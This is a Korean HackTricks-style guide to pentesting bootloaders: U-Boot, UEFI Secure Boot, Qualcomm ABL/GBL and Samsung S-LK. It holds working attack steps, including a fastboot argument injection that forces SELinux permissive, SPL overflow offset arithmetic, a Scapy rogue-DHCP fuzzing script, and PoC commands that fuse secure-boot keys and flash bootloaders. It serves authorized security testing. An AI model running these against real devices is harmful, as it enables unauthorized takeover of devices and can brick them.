# <span class="translation-source-anchor" id="bootloader-testing"></span>부트로더 테스트

{{#include ../../banners/hacktricks-training.md}}

다음 단계는 기기 시작 구성을 수정하고 U-Boot 및 UEFI 계열 로더와 같은 부트로더를 테스트할 때 권장됩니다. 초기 코드 실행을 확보하고, 서명 및 롤백 보호를 평가하며, 복구 또는 네트워크 부팅 경로를 악용하는 데 집중하세요.

관련 항목: bl2_ext 패치를 통한 MediaTek 보안 부팅 우회:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>U-Boot에서 빠르게 얻을 수 있는 성과와 환경 변수 악용

1. 인터프리터 셸에 접근하기
   - 부팅 중 `bootcmd`가 실행되기 전에 알려진 중단 키(흔히 아무 키나, 0, 스페이스바 또는 보드별 "매직" 키 조합)를 눌러 U-Boot 프롬프트로 진입하세요.<sup>[[1]](#references)</sup>

2. 부팅 상태 및 변수 검사
   - 유용한 명령:
     - `printenv`(환경 변수 출력)
     - `bdinfo`(보드 정보, 메모리 주소)
     - `help bootm; help booti; help bootz`(지원되는 커널 부팅 방식)
     - `help ext4load; help fatload; help tftpboot`(사용 가능한 로더)

3. 루트 셸을 얻도록 부팅 인수 수정
   - 정상적인 init 대신 커널이 셸로 진입하도록 `init=/bin/sh`를 추가하세요:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. TFTP 서버에서 네트워크 부팅
   - 네트워크를 구성하고 LAN에서 커널/FIT 이미지를 가져오세요:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. 환경 변수를 통해 변경 사항 유지
   - 환경 변수 저장소가 쓰기 보호되어 있지 않다면 제어 권한을 유지할 수 있습니다:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - 대체 경로에 영향을 주는 `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` 같은 변수를 확인하세요. 잘못 구성된 값으로 셸에 반복해서 진입할 수 있습니다.

6. 디버그/안전하지 않은 기능 확인
   - 다음 항목을 찾아보세요: `bootdelay` > 0, 비활성화된 `autoboot`, 제한 없이 사용할 수 있는 `usb start; fatload usb 0:1 ...`, 직렬 포트를 통한 `loady`/`loads`, 신뢰할 수 없는 미디어에서의 `env import`, 그리고 서명 검사 없이 로드되는 커널/램디스크.

7. U-Boot 이미지/검증 테스트
   - 플랫폼이 FIT 이미지를 사용한 보안 부팅/검증 부팅을 표방한다면, 서명되지 않은 이미지와 변조된 이미지를 모두 시도하세요:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE`가 없거나 레거시 `verify=n` 동작을 사용하면 대개 임의의 페이로드를 부팅할 수 있습니다.
   - 단순히 허용/거부 결과에서 멈추지 마세요. 최근 FIT 연구에 따르면 검증 경로 자체가 사전 인증 공격 표면이 될 수 있습니다. 외부에 저장된 FIT 데이터(`data-offset`, `data-position`, `data-size`), 서명된 구성 선택, `loadables`, 오버레이 및 `extra-conf` 처리를 대상으로 부정 테스트를 수행하세요.
   - 일치하는 소스 트리가 있다면 `test/vboot/vboot_test.sh`를 사용해 실제 하드웨어를 건드리기 전에 U-Boot 샌드박스에서 FIT 검증 동작을 빠르게 재현할 수 있습니다.<sup>[[10]](#references)</sup>

8. Standard Boot(`bootstd`), `extlinux` 및 스크립트 부팅 흐름
   - 최신 U-Boot 빌드에서 `bootcmd`는 흔히 Standard Boot를 감싸는 래퍼일 뿐입니다. 따라서 겉으로 보이는 환경이 무해해 보여도 쓰기 가능한 미디어, PXE 또는 SPI 플래시가 실제 신뢰 경계가 될 수 있습니다.
   - `extlinux` 부팅 메서드는 `/` 및 `/boot` 아래에서 `extlinux/extlinux.conf`를 검색하고, 스크립트 부팅 메서드는 먼저 `boot.scr.uimg`를 검색한 뒤 `boot.scr`을 검색합니다. 네트워크 부팅에서는 스크립트 파일 이름을 `boot_script_dhcp`에서 가져올 수 있습니다.
   - 유용한 초기 분석 명령:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - 테스트할 악용 사례: `boot_targets`에서 우선순위가 더 높은 공격자 제어 USB/SD 미디어, 쓰기 가능한 `/boot/extlinux/extlinux.conf`, `boot.scr`을 제공하는 악성 TFTP 서버, 또는 `script_offset_f`를 통한 SPI 기반 스크립트 실행.
   - 플랫폼이 FIT 검증에 의존한다면, 이미지별로만이 아니라 구성 수준에서도 구성이 서명되는지 확인하세요. `required-mode=all`은 필수 키 중 하나만 허용하는 것보다 더 강력합니다.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>검증 전에 복사되는 SPL 외부 FIT 데이터

SPL FIT 로딩에서는 구성이 온전하게 서명되어 있어도 외부 페이로드 메타데이터가 안전해지는 것은 아닙니다. U-Boot는 `data-position`, `data-offset` 및 `data-size`를 서명된 구성 속성에서 제외합니다. 영향을 받는 `load_simple_fit()` 경로에서 SPL은 이 필드로부터 소스 오프셋과 복사 길이를 산출한 다음 이미지 해시를 확인하기 `info->read()` **전에** 호출합니다. 따라서 쓰기 가능한 부팅 미디어에 조작된 FIT를 두면 서명을 위조하지 않고도 RAM을 덮어쓸 수 있습니다. 서명된 `load` 속성은 일반적으로 대상 주소를 고정하므로, 먼저 그 주소에서 시작하는 초과 크기 복사로 스택이나 다른 제어 데이터에 도달할 수 있는지 확인하세요.<sup>[[15]](#references)[[16]](#references)</sup>

플래시 읽기를 가정하지 말고 보드의 실제 로더와 메모리 맵을 추적하세요. 시연된 RAM 로더는 `spl_ram_load_read()`와 `memcpy()`에 도달했습니다. 호출 지점에서 `fit_offset`과 리더가 더하는 FIT 기본 주소, 로더의 블록 길이(`spl_get_bl_len(info)`), 포크별 정렬값, 그 결과로 계산되는 `read_offset` 및 전송 `size`, 대상 `src_ptr`, 저장된 반환 주소의 위치를 기록하세요. 연속적으로 매핑된 소스 영역이 필요한 복사 거리를 포함하는지, 대상과 겹치는지, 소스 위치의 바이트로 공격자 제어 FIT 데이터 안을 가리키는 포인터를 구성할 수 있는지 확인하세요. 전체 포인터로 로더의 정렬 제약을 충족할 수 없다면 일반적인 [반환 주소 부분 덮어쓰기 기법](../../binary-exploitation/stack-overflow/ret2win/)을 적용할 수 있습니다.<sup>[[16]](#references)</sup>

연구진의 32비트 AST2600 테스트 빌드에서 `src_ptr`는 `0x80001000`이었고 `memcpy`의 저장된 반환 주소는 `0x902ffe24`에 있었습니다. 연구진은 OpenBMC의 스택 배치 및 정렬 헬퍼를 적용해 수정한 업스트림 빌드를 사용했습니다. RAM 리더는 FIT 기본 주소 `0x10000`을 더했고, 이 헬퍼들은 소스 오프셋을 `ARCH_DMA_MINALIGN`(64바이트)에 맞춰 내림했습니다. `0x902fffe4`에 있는 유용한 리틀엔디안 포인터와 마지막 한 바이트를 남기는 복사로 저장된 반환 주소의 하위 3바이트만 바뀌었고, 이미 알려진 상위 0바이트는 보존되었습니다. 반면 업스트림 RAM 로더는 블록 길이로 1바이트를 사용하므로, 이 64바이트 정렬 및 부분 덮어쓰기 우회 방법은 SPL의 일반적인 요구사항이 아닙니다. 빌드마다 주소, 로더 블록 길이 및 복사 범위를 다시 산출하세요. 아래의 원래 계산에서 `fit_offset`은 RAM 리더가 더하는 유효 FIT 기본 주소를 뜻하며, 반드시 `load_simple_fit()`에 전달되는 인수를 뜻하지는 않습니다.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

업스트림 수정 사항은 `info->read()` 전에 원시 `data-size`와 **블록 정렬된** 전송 크기 모두에 상한을 둡니다. 오버레이 경로는 실제 버퍼 용량을 전달하지만, 다른 호출자는 `CONFIG_SYS_BOOTM_LEN`을 사용합니다. 이는 넉넉한 상한일 뿐, 대상 메모리에 그만큼의 여유 공간이 있다는 보장은 아닙니다. 벤더 포크를 평가할 때는 해당 검사가 있는지 확인하고, 허용된 복사 범위를 보드의 실제 SPL 스택 및 예약 영역과 비교하세요.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>네트워크 부팅 표면(DHCP/PXE) 및 악성 서버

9. PXE/DHCP 매개변수 퍼징
   - U-Boot의 레거시 BOOTP/DHCP 처리에는 메모리 안전성 문제가 발생한 적이 있습니다. 예를 들어 CVE‑2024‑42040은 조작된 DHCP 응답을 통한 메모리 노출을 설명합니다. 이 응답은 U-Boot 메모리의 바이트를 네트워크로 유출할 수 있습니다.<sup>[[4]](#references)</sup> 지나치게 길거나 예외적인 값(옵션 67 부팅 파일 이름, 벤더 옵션, 파일/서버 이름 필드)을 사용해 DHCP/PXE 코드 경로를 시험하고, 멈춤이나 정보 유출이 발생하는지 관찰하세요.
   - 네트워크 부팅 중 부팅 매개변수를 부하 테스트하기 위한 최소 Scapy 코드 조각:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - 또한 PXE 파일 이름 필드가 OS 측 프로비저닝 스크립트로 이어지는 경우, 정제되지 않은 채 셸/로더 로직에 전달되는지 검증하세요.

10. 악성 DHCP 서버를 이용한 명령 주입 테스트
   - 악성 DHCP/PXE 서비스를 설정하고 파일 이름이나 옵션 필드에 문자를 주입해 부팅 체인의 후속 단계에서 명령 인터프리터에 도달하는지 시험하세요. Metasploit의 DHCP 보조 모듈, `dnsmasq` 또는 사용자 지정 Scapy 스크립트가 적합합니다. 먼저 실험실 네트워크를 격리하세요.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>정상 부팅을 우회하는 SoC ROM 복구 모드

많은 SoC에는 플래시 이미지가 잘못된 경우에도 USB/UART를 통해 코드를 받는 BootROM "로더" 모드가 있습니다. 보안 부팅 퓨즈가 설정되지 않았다면, 이 모드로 부팅 체인의 매우 초기 단계에서 임의 코드 실행이 가능할 수 있습니다.

- NXP i.MX(직렬 다운로드 모드)
  - 도구: `uuu`(mfgtools3) 또는 `imx-usb-loader`.
  - 예: `imx-usb-loader u-boot.imx`를 사용해 사용자 지정 U-Boot를 RAM으로 전송하고 실행합니다.
- Allwinner(FEL)
  - 도구: `sunxi-fel`.
  - 예: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` 또는 `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip(MaskROM)
  - 도구: `rkdeveloptool`.
  - 예: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin`을 사용해 로더를 준비하고 사용자 지정 U-Boot를 업로드합니다.

기기에 보안 부팅 eFuse/OTP가 구워져 있는지 평가하세요. 그렇지 않다면 BootROM 다운로드 모드는 SRAM/DRAM에서 1단계 페이로드를 직접 실행하여 상위 수준의 검증(U-Boot, 커널, rootfs)을 우회하는 경우가 많습니다.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI/PC급 부트로더: 빠른 점검

11. ESP 변조, 롤백 및 키 등록 테스트
   - EFI 시스템 파티션(ESP)을 마운트하고 다음 부트로더 구성 요소가 있는지 확인합니다: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, 공급업체 로고 경로.
   - 가능한 경우 OS에서 Secure Boot 상태와 키 데이터베이스를 덤프합니다:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - 플랫폼이 Setup Mode에 있거나, 인증되지 않은 키 등록을 허용하거나, 테스트용/기본 Platform Key(PKfail 유형)가 탑재된 경우, 로컬 관리자나 물리적 공격자가 자신의 KEK/db를 등록하여 Secure Boot가 “활성화”된 것처럼 보이게 하면서 임의의 EFI 바이너리로 부팅할 수 있습니다.<sup>[[3]](#references)</sup>
   - Secure Boot 해지 목록(dbx)이 최신이 아니라면 다운그레이드되었거나 알려진 취약점이 있는 서명된 부트 구성 요소로 부팅을 시도합니다. 플랫폼이 여전히 오래된 shim/bootmanager를 신뢰한다면, ESP에서 자신의 커널 또는 `grub.cfg`를 로드해 지속성을 확보할 수 있는 경우가 많습니다.
   - Windows에서는 패치된 호스트도 펌웨어 `dbx`에 `Microsoft Windows Production PCA 2011` 서명자가 없으면 취약한 서명 부트 관리자를 계속 받아들일 수 있습니다. BlackX에서 관찰된 사례와 같습니다.<sup>[[13]](#references)[[14]](#references)</sup> Baton Drop 방식의 우회로 공격자가 MOK를 등록할 수 있으며, 이후 정상적인 shim이 해당 키로 서명된 EFI 페이로드를 다음 부팅 때 로드할 수 있습니다.<sup>[[12]](#references)[[13]](#references)</sup> 나중에 기존 Windows 서명자를 해지해도 등록된 MOK는 제거되지 않으므로, 해당 shim이 계속 신뢰된다면 shim 기반 경로가 지속될 수 있습니다.<sup>[[12]](#references)</sup>
   - 승인된 UEFI 머신에서 이 롤백 경로를 테스트하기 전에 Windows 업데이트 기록만 보지 말고 **실제 적용된 펌웨어 해지 상태**를 확인하세요.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft는 `dbx`의 2011 서명자를 확인하는 다음 읽기 전용 관리자 권한 PowerShell 명령을 제공합니다:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False`는 단서일 뿐입니다. 복구 가능한 실험실 환경에서 특정 서명 부트 구성 요소와 다른 해지 항목을 확인하세요.<sup>[[12]](#references)[[14]](#references)</sup> 보류 중인 레지스트리 업데이트나 만료된 서명 인증서는 `dbx` 해지가 완료된 것과 같지 않습니다.<sup>[[13]](#references)[[14]](#references)</sup>

12. 오래된 shim / SBAT / dbx 해지 테스트
   - 해지 정보가 오래된 경우, 오래된 Microsoft 서명 shim과 공급업체 포크가 BYOVD 방식의 부트킷 경로로 작동할 수 있습니다. 격리된 실험실에서 과거에 취약했던 shim을 ESP에 넣고 자신의 `grubx64.efi` 또는 커널을 체인 로드해 보세요.<sup>[[11]](#references)</sup>
   - 빠른 1차 점검:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - 해지 목록에 있는 shim이 계속 실행된다면 펌웨어/OS의 `dbx` 업데이트가 오래되었거나, 업스트림 SBAT 보호 기능을 적용하지 않은 포크 로더를 신뢰하는 것입니다.

13. 부팅 로고 파싱 취약점(LogoFAIL 유형)
   - 여러 OEM/IBV 펌웨어에서 부팅 로고를 처리하는 DXE의 이미지 파싱 취약점이 발견되었습니다. 공격자가 공급업체별 경로(예: `\EFI\<vendor>\logo\*.bmp`)에 조작된 이미지를 ESP에 넣고 재부팅할 수 있다면 Secure Boot가 활성화되어 있어도 부팅 초기에 코드가 실행될 수 있습니다. 플랫폼이 사용자가 제공한 로고를 허용하는지, 해당 경로를 OS에서 쓸 수 있는지 테스트하세요.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Android/Qualcomm ABL + GBL(Android 16)의 신뢰 공백

Qualcomm의 ABL을 사용해 **일반 부트로더 라이브러리(GBL)** 를 로드하는 Android 16 기기에서는 ABL이 `efisp` 파티션에서 로드하는 UEFI 앱을 **인증하는지** 확인하세요. ABL이 UEFI 앱의 **존재 여부**만 확인하고 서명을 검증하지 않는다면, `efisp`에 쓰기 권한을 얻는 것만으로 부팅 시 **OS 사전 단계에서 서명되지 않은 코드 실행**이 가능해집니다.<sup>[[6]](#references)[[7]](#references)</sup>

실제 점검 항목 및 악용 경로:

- **efisp 쓰기 프리미티브**: 사용자 지정 UEFI 앱을 `efisp`에 기록할 방법이 필요합니다(루트/권한 서비스, OEM 앱 버그, 복구/fastboot 경로). 이 방법이 없으면 GBL 로딩 취약점에 직접 접근할 수 없습니다.<sup>[[6]](#references)</sup>
- **fastboot OEM 인수 삽입** (ABL 버그): 일부 빌드는 `fastboot oem set-gpu-preemption`에 추가 토큰을 허용하고 이를 커널 명령줄에 덧붙입니다. 이를 이용해 SELinux를 permissive 모드로 강제하여 보호된 파티션에 쓸 수 있습니다:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  기기가 패치된 경우 이 명령은 추가 인수를 거부해야 합니다.<sup>[[5]](#references)[[6]](#references)</sup>
- **영구 플래그를 통한 부트로더 잠금 해제**: 부팅 단계 페이로드는 영구 잠금 해제 플래그(예: `is_unlocked=1`, `is_unlocked_critical=1`)를 변경해 OEM 서버/승인 절차 없이 `fastboot oem unlock`을 흉내 낼 수 있습니다. 다음 재부팅 후에도 지속되는 상태 변경입니다.<sup>[[6]](#references)</sup>

방어 및 분류 참고 사항:

- ABL이 `efisp`에서 가져온 GBL/UEFI 페이로드의 서명을 검증하는지 확인하세요. 검증하지 않는다면 `efisp`를 고위험 지속성 공격 표면으로 간주하세요.
- ABL fastboot OEM 핸들러가 **인수 개수를 검증**하고 추가 토큰을 거부하도록 패치되었는지 확인하세요.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Samsung S-LK 압축 다운로드 콜백 덮어쓰기 및 KEY2 퓨징

S-LK PoC는 Exynos `s5e8825` 및 `s5e9925`에서 이 로컬 USB 경로를 구현합니다. 모델명만으로는 호환성을 확인할 수 없습니다.<sup>[[17]](#references)</sup> Odin 다운로드 프로토콜을 통해 로더를 준비하고, 압축 다운로드 출력을 진행해 USB 응답 콜백에 도달할 수 있게 한 다음, 해당 콜백을 준비된 코드 내 포인터로 대체합니다.<sup>[[19]](#references)</sup> 리졸버는 콜백, 버퍼 레이아웃, 블록 I/O 루틴 및 실행 가능한 매핑을 제공된 LK 이미지에서 추출하고 예상치 못한 레이아웃은 거부하지만, 기기에서 동일한 이미지가 실행되는지는 확인할 수 없습니다.<sup>[[18]](#references)</sup> 퓨즈가 설정되지 않은 BootROM 다운로드 경로와 달리, 이 방식은 먼저 실행 중인 부트로더 내부에서 코드를 실행한 다음 신뢰 상태를 변경합니다.<sup>[[19]](#references)[[21]](#references)</sup>

일치하는 기본 부트로더 아카이브와 기기 PIT를 사용하고, `sign_bl.py`에서 요구하는 서명 자료를 준비합니다.<sup>[[20]](#references)</sup> 서명 도구는 기록하기 전에 BL/PIT 제품 식별 정보와 파티션 크기를 확인합니다. 재서명된 출력을 기록합니다.<sup>[[20]](#references)</sup> 서명 작업을 수행하기 전에 Cargo로 저장소의 Rust Android 재서명 도구를 빌드합니다.<sup>[[17]](#references)</sup> 빌드 스크립트는 오프셋 리졸버를 호출하고 로더용 부트로더와 PIT를 패키징합니다. 다른 빌드의 오프셋이나 번들을 재사용하지 마세요.<sup>[[22]](#references)</sup> Odin 모드에서 libusb를 통해 휴대폰에 접근할 수 있는 경우, 문서에 설명된 작업 순서는 다음과 같습니다.<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

로더는 번들과 PIT 매핑을 검증하고, OTP 서비스를 호출해 Secure Boot KEY2를 기록하고 활성화한 다음, LK 블록 I/O 루틴을 통해 부트로더 이미지와 PIT를 플래시하고 읽기 되돌림 해시를 확인합니다.<sup>[[21]](#references)</sup> **퓨즈 작업이 플래싱보다 먼저 수행됩니다**: 이후 플래시 오류가 발생하면 일치하는 이미지 세트가 완성되지 않은 상태에서 신뢰 상태만 변경될 수 있습니다.<sup>[[21]](#references)</sup> 이 작업은 복구 가능성이 중요한 부트 체인 작업으로 취급해야 하며, 다른 Samsung 플랫폼을 위한 범용 잠금 해제가 아닙니다.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>하드웨어 주의 사항

초기 부팅 중 SPI/NAND 플래시를 다룰 때(예: 읽기를 우회하려고 핀을 접지하는 경우) 주의하고, 항상 플래시 데이터시트를 확인하세요. 타이밍이 맞지 않는 단락은 기기나 프로그래머를 손상시킬 수 있습니다.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>참고 및 추가 팁

- `env export -t ${loadaddr}` 및 `env import -t ${loadaddr}`를 사용해 RAM과 저장 장치 사이에서 환경 블롭을 옮겨 보세요. 일부 플랫폼에서는 인증 없이 이동식 미디어에서 환경을 가져올 수 있습니다.
- `extlinux.conf`를 통해 부팅하는 Linux 기반 시스템에서 지속성을 확보하려면, 서명 검사가 적용되지 않은 경우 부팅 파티션의 `APPEND` 행을 수정해(`init=/bin/sh` 또는 `rd.break`를 삽입해) 충분한 경우가 많습니다.
- 대상 기기가 듀얼 슬롯/A/B 업데이트를 사용하는 경우, 부트로더 자체 외부의 업데이터 전용 신뢰 공백을 놓치지 않도록 [펌웨어 분석 개요](README.md)의 롤백 방지 및 슬롯 비동기화 기법을 검토하세요.
- 사용자 공간에 `fw_printenv/fw_setenv`가 있다면 `/etc/fw_env.config`가 실제 환경 변수 저장소와 일치하는지 확인하세요. 오프셋이 잘못 설정되면 엉뚱한 MTD 영역을 읽거나 쓸 수 있습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [펌웨어 보안 테스트 방법론](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [LogoFAIL 발견: 시스템 부팅 중 이미지 파싱의 위험](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: 신뢰할 수 없는 플랫폼 키가 UEFI 생태계의 보안 부팅을 무너뜨리다](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [CVE-2024-42040 상세 정보](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [선점당하다: 정제되지 않은 문자열 두 개를 이용한 Xiaomi 잠금 해제](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Qualcomm Snapdragon 8 Elite GBL 익스플로잇으로 공격자가 부트로더 잠금 해제 가능](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Generic Bootloader(GBL) 아키텍처](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: 신뢰할 수 없는 입력이 커널 명령줄에 전달되는 문제 수정](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: set-hw-fence-value 명령 검사 추가](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [부팅 불가: U-Boot의 FIT 서명 검증 무력화](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [취약점 노트 VU#616257 - Microsoft 서명 UEFI shim 부트로더, Secure Boot 우회에 취약](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus UEFI 부트킷: 신화가 사실로 확인되다](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: BlackLotus와 유사한 UEFI 부트킷](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Secure Boot 변경을 위해 Windows 부팅 관리자의 해지 항목을 관리하는 방법](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot 패치: 외부 데이터를 읽기 전에 크기 제한하기](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [숨겨진 혜택: U-Boot SPL의 서명 검증 우회](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: S-LK용 서명되지 않은 코드 로드](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [S-LK 플랫폼 오프셋 확인기](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odin 로더 및 퓨즈 드라이버](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LK 부트로더 및 PIT 서명 워크플로](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK 로더 페이로드](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [S-LK 로더 빌드 스크립트](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
